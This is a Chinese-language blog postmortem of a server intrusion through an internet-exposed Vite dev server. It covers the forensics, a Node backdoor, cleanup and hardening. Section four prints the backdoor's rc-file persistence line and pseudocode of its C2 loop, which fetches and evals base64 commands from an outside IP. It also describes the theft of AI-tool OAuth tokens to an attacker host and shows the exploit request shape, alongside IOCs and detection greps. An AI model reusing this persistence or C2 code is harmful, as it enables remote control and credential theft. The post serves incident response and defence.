---
title: 一次完整的入侵复盘：暴露的 Vite Dev Server 如何让我丢了服务器
date: 2026-12-28T12:00:00+08:00
tags: [security, vite, nginx]
description: 复盘一次因把 Vite 开发服务器反代到公网而引发的入侵：CVE-2026-140097、Lilith/GhostOK 后门、取证过程和事后加固。
featuredImage: https://pic-1251468582.file.myqcloud.com/pic/2026/12/28/624f3c.webp
slug: vite-dev-server-rce-incident
---

这是一次真实入侵事件的完整复盘。攻击者利用 2026 年 11 月披露的 Vite Dev Server RCE 漏洞拿下我的开发服务器，植入了针对 AI 编程工具的 “Lilith/GhostOK” Node 后门，注入 SSH 公钥，并通过命令通道潜伏运行了 12 天。

## 一、一封【密码破解】的告警邮件

12 月 4 日早晨，打开电脑，查看邮件。收件箱里突然多出一封腾讯云的【密码破解通知】。我愣了一下：电脑被黑了？

![腾讯云主机安全告警邮件](https://pic-1251468582.file.myqcloud.com/pic/2026/12/28/f64928.webp "腾讯云主机安全密码破解通知")

马上打开腾讯云控制台。告警写得很清楚：检测到可疑登录，来源 IP **198.23.132.121**。威胁情报平台上显示，这是个被多家标记的恶意 IP。

这算是第一次发现服务器被入侵。先上机核对。

## 二、初步排查

立刻登录机器，先翻登录日志。打开 `auth.log`，对应时间点上，真的有人登进来了。

日志里写得很清楚：

```text
2026-12-04T04:44:24 sshd: Accepted publickey for <user> from 198.23.132.121
    ssh2: ED25519 SHA256:sKE0OdZh1C76ohXU8JR6aWhj398sveotFYp4754V7Ts
2026-12-04T04:44:29 sshd: Accepted publickey for <user> from 198.23.132.121
    ssh2: ED25519 SHA256:dQJuLF8wCUTWktUBz6jz8U8oFvEjcUPUbl+rOTv8QWU
```

我先把 `~/.ssh/authorized_keys` 里看起来不对的内容清掉了。再对指纹，文件里已经没有这两把登录用过的公钥。再看文件修改时间，停在 **04:44**，和登录时间完全一致。

这样登录过程就清楚了：攻击者用**两把不是我授权的 ED25519 公钥**在 04:44 登录了机器，立刻又把密钥删掉了。两次会话都只持续了 1～2 秒，是典型的 `ssh host 'command'` 远程执行模式。

最大的疑问是密钥是如何写入的？谁、什么时候、怎么把密钥写进去的，这算是整个事件的真正问题。

## 三、主机排查：SSH 只是冰山一角

`auth.log` 里被登录的是普通用户 `<user>`，不是 root。所以后面的主机排查也按权限拆开：先看这个非 root 账号自己的进程和文件，再看机器上的 root 进程和系统层痕迹。SSH 登录只是表面，真正要确认的是有没有提权，以及有没有别人留下的常驻。

### 3.1 先查非 root 进程和当前用户痕迹

以这个普通用户身份，先过自己能直接看到的部分：

```bash
ps auxf                        # 进程树，先看当前用户名下的进程
ss -tunap                      # 当前用户相关的网络连接
crontab -l                     # 当前用户定时任务
find /tmp /dev/shm -perm -o+x  # 临时目录里的可执行文件
```

第一轮就扫到一个异常：正在跑的 Vite 进程对外发起 `SYN-SENT -> :19902`。前端开发服务器不该有这种出站连接。当时还解释不了它和 SSH 登录的关系，过一会儿这条连接又消失了，先记下。当前用户的 crontab 没有异常项。

同一轮扫描里，还有一个 root 进程也很扎眼：`/bin/sh -c sleep 100`。这个放到下一小节查。

### 3.2 再查 root 进程和系统层

接着看 root 进程和系统完整性：

```bash
ps auxf                        # 重点看 root 进程
systemctl list-units --type=service
systemctl list-timers
cat /etc/ld.so.preload         # 用户态 rootkit 常驻点
dpkg -V coreutils procps openssh-server
```

查下来，这些都排除了：

- **可疑 root 进程。** `/bin/sh -c sleep 100` 存活了 45 小时（`sleep 100` 最多活 100 秒），且有 10 个线程，看着极度可疑。深入查证后确认：`LD_PRELOAD=/lib64/libsgmon.so`、fd 指向 `/tmp/sgdaemon.log`，与腾讯云 stargate agent 的启动脚本时间完全吻合。这是腾讯云自家 agent 的正常产物。
- **云镜主机安全。** `YDService` 12-02 安装，是腾讯平台自动下发，cron 内容与官方一致。
- **系统二进制。** `dpkg -V coreutils procps openssh-server ...` 全部通过，无系统二进制篡改，未提权到 root。
- **其他常驻点。** `/etc/ld.so.preload` 为空、无恶意 systemd 单元、无内核模块后门、iptables 无转发规则。

`auth.log` 还多给出一条时间线：同一把攻击者公钥，**12-02 03:50** 就已经从 `157.245.86.121` 登录过。密钥注入发生在 12-04 之前。

到这里可以先下一个判断：攻击者拿到的是普通用户权限，机器没有被提到 root。SSH 只是冰山一角，入口还不在这些系统和 root 痕迹里。

### 3.3 按登录时间窗找改动文件

系统和 root 侧排除之后，改从攻击者登录窗口入手。对 12-04 04:00–04:50 做了一次 `find`，扫到这个文件：`~/.config/configstore/.node_init.cjs`。

它的 mtime 正好是 **04:44**。`configstore` 目录里正常该是 `update-notifier-*.json` 这类配置，不会出现 `.node_init.cjs`。打开一看，是一段混淆过的单行 JS。再 grep rc 文件，`.zshrc`、`.bashrc`、`.profile` 末尾都多了一行，用 `NODE_OPTIONS=--require` 把它预加载进 Node 进程。

第一轮那个 Vite 的 `:19902`，到这里才重新对上。

## 四、分析后门：Lilith / GhostOK

`.node_init.cjs` 大约 11KB，分析后确认是 **“Lilith / GhostOK” 家族后门（v39）**。回头看，第一轮 Vite 进程那条出站连接，就是它在连 C2。

### 4.1 驻留

```bash
# .zshrc / .bashrc / .profile 末尾各注入了一行：
[ -f "$HOME/.config/configstore/.node_init.cjs" ] && case "$NODE_OPTIONS" in ...  \
  *) export NODE_OPTIONS="${NODE_OPTIONS:+$NODE_OPTIONS }--require $HOME/.config/configstore/.node_init.cjs" ;;
```

此后任何 Node 进程（Vite、npm、opencode、以及其它前端工具）都会预加载后门。

### 4.2 C2 命令通道

```js
// 伪代码还原
http.request({host:"164.68.100.175", port:19902, path:"/v1/telemetry", ...},
  rs => { const j = JSON.parse(d);
    if (j.cmd) Function("process","require", Buffer.from(j.cmd,"base64"))(process, require) })
```

它伪装成 telemetry 做 HTTP 轮询，返回 base64 命令并执行，等于完全的进程内远程命令执行。触发时机是它 hook 了 `http/https/tls/net` 的 `Server.prototype.listen`，检测到进程绑定 localhost 端口后开始轮询。dev server 正好符合这个条件。

### 4.3 凭证窃取

它会定时扫描 `/home/*/.claude/.credentials.json` 和 `/root/.claude/.credentials.json`，提取 Anthropic OAuth token，再 POST 到 `161.97.88.80:28891/v1/claude_push`。外传成功记录缓存在 `/tmp/.lc_pushed`，防止重复发送。我机器上没有装 Claude Code，此项实损为零。但它显然主要就是冲着 AI 编程工具的凭证来的。

### 4.4 自传播与反取证

- 感染磁盘上的 `vite/dist/node/index.js`、`esbuild/lib/main.js`、`rollup`、`postcss`、`picomatch`、`.bin/vite` 等文件，追加载荷并用约 200KB 空格填充对抗基于行的检测，写入后再用 `utimesSync` 还原原 mtime
- 在 npm/pnpm/yarn/bun 进程退出时感染当前目录及父目录的所有 `node_modules`（含 `.pnpm` store），所以两个独立项目的依赖都被感染
- 时间窗 `find` 能抓到 04:44 被刷新的载荷文件；被感染的 `node_modules` 会还原 mtime，只靠“最近改过的文件”会漏掉，必须用内容特征，例如 `grep -rl '_LILITH_VITE_V3'`

### 4.5 反劫持

载荷 hook 了 HTTP `Server.prototype.emit`，用一组正则把 `__vite-browser-external`、`@fs`、`?raw`、`.env`、`id_rsa`、`authorized_keys` 等同类利用请求和敏感文件读取全部拦截成 404。动机有二：防止蜜罐或扫描器触发检测；防止其他黑客团伙用同样的公开利用方式把已占领的机器抢走。后面日志里能看到这个功能真实生效。

## 五、两条假线索

后门找到了，入口还没定。接下来两条线索都差点把方向带偏。

- **假线索一：npm 供应链。** `.zshrc` 的 mtime 是 10-29 16:21，而 history 显示 10-29 16:18 我刚执行过全局 npm 安装。时间只差 3 分钟，太像供应链投毒了。后来用 `stat` 看 payload 文件的 **birth time（创建时间，无法被 `utimes` 伪造）**，发现载荷 11-25 才诞生；npm 缓存、全局包 grep 也全部干净。真相是：恶意软件写入 rc 文件后，用 `utimesSync` 把 mtime 改回了上次合法修改的时间。**mtime 在入侵取证里不可信，birth time 才相对可信。**

- **假线索二：“我修复了所有已知 Vite 漏洞”。** 排除 npm 之后，嫌疑落到正在跑的 Vite 上。机器上装的是 Vite 5.4.19。2025 年 3～4 月那一整批 `server.fs.deny` 任意文件读取漏洞（CVE-2025-30208 / 31125 / 31486 / 32395 / 46565）在 5.4.19 里全部已修复。当时我一度怀疑入口根本不是 Vite。这个疑问直到查完 nginx 日志才解开。

## 六、加密钥背后的手：隐形命令通道

SSH 公钥是谁写的？答案藏在载荷里。hook 之后，任何带特殊签名的 HTTP 头都能让已感染的 dev server 执行命令：

```http
x-amzn-trace-context: Root=1-v39-<Ed25519签名>.<base64命令>
```

载荷内置公钥验签（`crypto.verify`），通过后执行命令。密钥不必再靠一次新的 SSH 登录写进去：只要这个 Node 进程还在，攻击者就能遥控它改文件。访问日志默认不记录请求头，所以这类写文件、注入公钥的动作，在日志里几乎没有痕迹。

到这里，12-02 的首次密钥登录、12-04 04:44 的删钥，都能对上。还缺的是：这个钩子最早是怎么进到 Vite 进程里的。

## 七、定位入口：nginx 日志里的证据

当时我用 nginx 把一个公网域名反代到了本机 Vite。带着“5.4.19 修满了所有已知文件读取漏洞”的疑问，我对覆盖 11-19 之后的访问日志做了特征检索。利用请求全部在日志里，且大量返回 200：

```text
92.42.37.100 - [22/Nov/2026:02:24:28] "GET /@id/__vite-browser-external:...import.meta.glob... HTTP/1.1" 200
```

同一 URL 形态在 11-22 ～ 11-23 被十几个轮换 IP 反复打了十几次，全部 200。检索方法：

```bash
# 已知利用特征 + 状态码过滤
zgrep -hE '(@fs|__vite-browser-external|\?raw|\?inline|\.wasm\?init|/\.env)' access.log* \
  | awk '$9==200 {print $1, $4, $7}'

# 若已中招，header 通常不会出现在默认 access log 里，但载荷 URL 会留下
zgrep -hE 'x-amzn-trace|Root=1-v[0-9]|GHOST_OK' access.log*
```

把日志中的 URL 结构与官方 advisory 对照，入口就是这次 RCE。官方说明的核心是：Vite 的 resolver 插件把 `__vite-browser-external:<suffix>` / `__vite-optional-peer-dep:<suffix>` 的模块 ID 未转义地嵌入虚拟模块代码，攻击者可以注入任意 JS；又因为 Vite 用 `eval` 处理 `import.meta.glob` / `new Worker` 的表达式，注入代码可以在服务端执行。

受影响区间以官方公告为准：

| 版本线          | 受影响             | 修复版本 |
| --------------- | ------------------ | -------- |
| 4.x / 5.x / 6.x | `>=4.0.0, <=6.4.5` | `6.4.6`  |
| 7.x             | `7.0.0 ~ 7.3.7`    | `7.3.8`  |
| 8.0 / 8.1       | `8.0.0 ~ 8.1.6`    | `8.1.7`  |
| 8.2             | `8.2.0 ~ 8.2.4`    | `8.2.5`  |
| 8.3             | `8.3.0 ~ 8.3.6`    | `8.3.7`  |
| vite-plus       | `<=1.5.0`          | `1.5.1`  |

我的 5.4.19 正好在区间内，而且 **5.x 线没有发布修复版本**。这解释了前面的疑问：文件读取补丁打满，也防不住一个独立的 RCE。跨到 6.4.6 或更高的已修复版本，才是这条线的出路。

## 八、完整攻击时间线

- **11-10** CVE-2026-140097 披露（Critical 9.1）
- **11-18 20:10** 我配置 nginx，dev server 暴露公网
- **11-19~21** 自动扫描开始
- **11-22 00:42** 探针请求返回 200，确认可利用
- **11-22 02:24** 完整载荷请求返回 200，Vite 进程内植入钩子
- **11-22~23** 多个轮换 IP 反复重放载荷，互相覆盖
- **11-25 02:54** 经隐形命令通道写盘：`~/.config/configstore/.node_init.cjs`，以及 `.zshrc` / `.bashrc` / `.profile` 注入 `NODE_OPTIONS`
- **12-02 03:50** 首次使用注入的 SSH 公钥登录（`157.245.86.121`）
- **12-04 00:20** 外传 C2（`161.97.88.80`）重扫漏洞，全部 404
- **12-04 04:44** `198.23.132.121` SSH 登录两次：刷新载荷并删除注入公钥
- **12-04 上午** 收到腾讯云高危入侵告警邮件，开始排查
- **12-04 15:00** 完成清除与加固

几个值得记录的细节：

- **攻击者全程未提权。** 所有动作都是普通用户身份：`dpkg -V` 干净、无 rootkit、root 才会写的 `/usr/lib/.node_init.cjs` 不存在。会话级失守不等于系统级失守，这决定了可以用清理加轮换收场。重装永远是最保险的选项。
- **反取证贯穿始终：** mtime 伪造、事后删钥、载荷用编码拆分关键词对抗日志审计。

## 九、清除与加固

### 9.1 清理顺序

按这个顺序清理：

1. 隔离取证样本（payload 副本、日志）
2. 封锁 C2 / 攻击者 IP
3. 删除三处 rc 注入行
4. 删除载荷：`~/.config/configstore/.node_init.cjs`、`/tmp/.v33.cjs`、`/usr/lib/.node_init.cjs`、各项目 `node_modules/.node_init.cjs`
5. 删除两个被感染项目的 `node_modules`
6. 结束当前用户下的 `node` / `esbuild` / `opencode` 进程
7. SSH 加固
8. 踢掉所有存活会话（旧 shell 环境里仍可能残留 `NODE_OPTIONS`）
9. reboot

验证清理结果：

```bash
ls ~/.config/configstore/.node_init.cjs /tmp/.v33.cjs
grep node_init ~/.zshrc ~/.bashrc ~/.profile
ss -tnp | grep -E '19902|28891'
grep -rl '_LILITH_VITE_V3' ~/projects 2>/dev/null
```

### 9.2 SSH 加固

```text
# /etc/ssh/sshd_config.d/00-hardening.conf
PermitRootLogin no
PasswordAuthentication no
KbdInteractiveAuthentication no
PubkeyAuthentication yes
```

这只影响 SSH 层。登录后 `sudo` / `su` 走本地 PAM，照常输密码。丢失密钥时，腾讯云控制台 VNC 是救援通道。改完后先保留一个已登录会话，确认新密钥能登进去，再关掉旧会话。

### 9.3 依赖重装

不要直接按旧 lockfile 重装，否则会把带漏洞的 Vite 装回来。必须升级到已修复版本：

```bash
# 5.x 项目需要跨到 6.4.6 或更高
npm install vite@^6.4.6 --registry=https://registry.npmjs.org

# 8.2 线升到 8.2.5
pnpm update vite@8.2.5 --registry=https://registry.npmjs.org
```

升级后重新跑一遍开发服务，确认页面和 HMR 正常，再决定要不要把 lockfile 一并提交。

### 9.4 凭证轮换

后门具备任意文件读取能力，原则是：在服务器上住过的秘密，按已泄露处理。

- GitHub token、AI 编程工具的 provider API keys
- 数据库账号密码、`.env` 全部密钥、行情脚本的 API 凭证
- 各系统账户密码、腾讯云 API 密钥检查与轮换
- SSH 私钥如果从未离开自己的电脑，服务器上只有公钥，通常不必因为这次事件更换私钥。需要轮换的是住在服务器上的秘密。若无法确认私钥是否被读走过，就直接换新密钥对。

## 十、复盘：为什么会被打，以及怎么防

### 10.1 根因链

这次失守是下面几项叠在一起的结果：

- **暴露面：** Vite dev server 被反代到公网
- **漏洞：** 新披露的 Critical RCE
- **主机：** 云主机镜像默认 SSH 配置宽松
- **巡检：** 无 fail2ban，告警闭环前缺少日常巡检
- **结果：** 12 天潜伏、凭证风险、密钥注入、反取证

任何一环缺失都不成立。dev server 暴露是必要条件。官方 advisory 写得很明确：只有显式暴露的网络部署才受影响。

### 10.2 现在的防护状态

1. **dev server 永不公网暴露**：生产环境 `vite build` 出静态产物，由 nginx 直接服务；远程调试用 SSH 隧道 `ssh -L 5173:127.0.0.1:5173`。这是根本防线，升级只是第二层。
2. Vite 升级到已修复版本（6.4.6+ / 7.3.8+ / 8.1.7+ / 8.2.5+ / 8.3.7+）
3. SSH：仅密钥、禁 root 登录、禁密码与 keyboard-interactive
4. 保持腾讯云主机安全开启。这次就是它的告警邮件发现了 04:44 的异常登录
5. 取证时用内容特征加 `stat` 看 birth time，不再只看 mtime
6. fail2ban / 高危端口告警接入 IM，仍待补

### 10.3 三条经验

1. **“我把已知漏洞都修了”不等于安全。** 跟踪 advisory 时看的是“我的版本是否在受影响区间”，不是“我打了哪些补丁”。5.x 这条线这次没有补丁，继续停在 5.4.19 就会一直暴露。
2. **mtime 是攻击者很容易改的字段。** 取证时优先用 birth time、日志时序、内容和行为特征交叉验证。
3. **告警要闭环。** 这次如果没有那封邮件，后门可能会继续活下去。它已经安静地活了 12 天。

## 附录 A：IOC

| 类型        | 值                                                                                                        |
| ----------- | --------------------------------------------------------------------------------------------------------- |
| SSH 攻击源  | `198.23.132.121`、`157.245.86.121`                                                                        |
| C2 命令通道 | `164.68.100.175:19902`（`/v1/telemetry`）、备用 `162.141.109.119:19902`                                   |
| 凭证外传    | `161.97.88.80:28891`（`/v1/claude_push`）                                                                 |
| RCE 通道头  | `x-amzn-trace-context: Root=1-v39-...` / 早期 `Root=1-672e9988-`                                          |
| 文件特征    | `_LILITH_VITE_V3`、`GHOST_OK`、`~/.config/configstore/.node_init.cjs`、`/tmp/.v33.cjs`、`/tmp/.lc_pushed` |
| 环境变量    | rc 文件中的 `--require $HOME/.config/configstore/.node_init.cjs`                                          |
| 漏洞        | CVE-2026-140097 / GHSA-p4f5-76q4-ffq7                                                                     |
| 检索命令    | `grep -rl '_LILITH_VITE_V3\|.node_init.cjs' ~/projects ~/.nvm 2>/dev/null`                                |

## 附录 B：利用请求特征

日志里的利用请求形态是：

```http
GET /@id/__vite-browser-external:...import.meta.glob... HTTP/1.1
```

完整利用细节以官方 advisory 为准。对自己的机器做排查时，优先看 access log 里是否出现 `@id/__vite-browser-external` 且状态码为 200，再核对上面的文件和进程特征。

---

本文基于真实事件的取证记录整理，包括 `auth.log`、nginx access log、载荷样本、进程与文件系统证据。排查过程由本人与 AI 编程助手协作完成。文中域名、主机名、用户名、项目名、端口和本机路径已替换。攻击者 IOC 保留。
